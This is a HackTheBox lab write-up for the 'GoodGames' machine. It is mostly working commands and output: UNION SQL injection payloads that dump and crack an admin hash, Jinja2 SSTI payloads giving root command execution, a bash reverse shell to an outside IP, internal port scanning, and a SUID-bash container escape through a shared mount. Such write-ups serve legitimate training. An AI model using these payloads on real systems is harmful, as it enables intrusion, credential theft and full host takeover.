---
layout: post
title: "HTB - GoodGames"
date: 2026-12-06
categories: [HackTheBox, Linux]
tags: [htb, writeup, linux, sqli, ssti, flask, docker, container-escape, privesc]
description: "UNION SQLi dumps admin credentials; Jinja2 SSTI on an internal Flask app gives root inside a container; shared mount abused to drop a SUID binary on the host."
---

# Enumeration

Single open port: HTTP on 80, running Apache 2.4.51 backed by Flask (Werkzeug/2.0.2, Python 3.9.2).

```
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.51
|_http-server-header: Werkzeug/2.0.2 Python/3.9.2
|_http-title: GoodGames | Community and Store
```

---

# Foothold

## SQL Injection — Login Bypass and Data Exfiltration

The login form is vulnerable to UNION-based SQL injection in the `email` parameter.

**DB and table enumeration:**

```sql
email=' union select 1,2,3,database() -- -
# → main

email=' union select 1,2,3,concat(table_name, ':') from INFORMATION_SCHEMA.TABLES where table_schema='main'-- -
# → blog:blog_comments:user:

email=' union select 1,2,3,concat(column_name, ':') from INFORMATION_SCHEMA.COLUMNS where table_name='user'-- -
# → id:email:password:name:
```

**Credential dump:**

```sql
email=' union select 1,2,3,concat(id,':',name,':',email,':',password) from user-- -
```

```
1:admin:admin@goodgames.htb:2b22337f218b2d82dfc3b6f77e7cb8ec2
```

The hash is MD5. Cracking it yields: `superadministrator`.

## Internal Administration Panel — SSTI

Logging in as `admin@goodgames.htb:superadministrator` redirects to a second application at `internal-administration.goodgames.htb`. The profile settings form reflects the `name` field directly into a Jinja2 template without sanitization.

**Detection:**

```http
POST /settings HTTP/1.1
Host: internal-administration.goodgames.htb
Content-Type: application/x-www-form-urlencoded
Cookie: session=<SESSION>

name=%7B%7B7*7%7D%7D
```

Response renders `49` in place of the name field — Jinja2 expression evaluated.

**RCE confirmation:**

{% raw %}
```
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}
→ uid=0(root) gid=0(root) groups=0(root)
```

The internal application runs as `root` inside a Docker container. Reading the user flag directly:

```
{{ cycler.__init__.__globals__.os.popen('cat /home/augustus/user.txt').read() }}
```

**Reverse shell:**

```
{{config.__class__.__init__.__globals__['os'].popen("bash -c 'bash -i >& /dev/tcp/10.10.15.140/4444 0>&1'").read()}}
```
{% endraw %}

```bash
nc -lnvp 4444
root@3a453ab39d3d:/#
```

---

# Lateral Movement

## Network Discovery from Container

```bash
for i in {1..254}; do (ping -c 1 172.19.0.${i} | grep "bytes from" &); done
# 172.19.0.1 (host) and 172.19.0.2 (container) respond
```

```bash
for port in {1..65535}; do echo > /dev/tcp/172.19.0.1/$port && echo "$port open"; done 2>/dev/null
# 22 open
# 80 open
```

The host exposes SSH. The admin password `superadministrator` is reused for the `augustus` account:

```bash
ssh augustus@172.19.0.1
# Password: superadministrator
augustus@GoodGames:~$ cat user.txt
```

---

# Privilege Escalation

## Docker Shared Mount — SUID Binary

Augustus's home directory (`/home/augustus`) is mounted into the container at the same path. As `root` inside the container, any file written there is owned by root on the host filesystem.

The technique: copy `bash` into the shared directory, set SUID from the container (where we are root), then execute it from the host with `-p` to preserve the effective UID:

**From the container:**

```bash
cp /bin/bash /home/augustus/bash
chown root:root /home/augustus/bash
chmod 4777 /home/augustus/bash
```

**SSH back as augustus on the host:**

```bash
ssh augustus@172.19.0.1
augustus@GoodGames:~$ ./bash -p
bash-5.0# whoami
root
bash-5.0# cat /root/root.txt
```
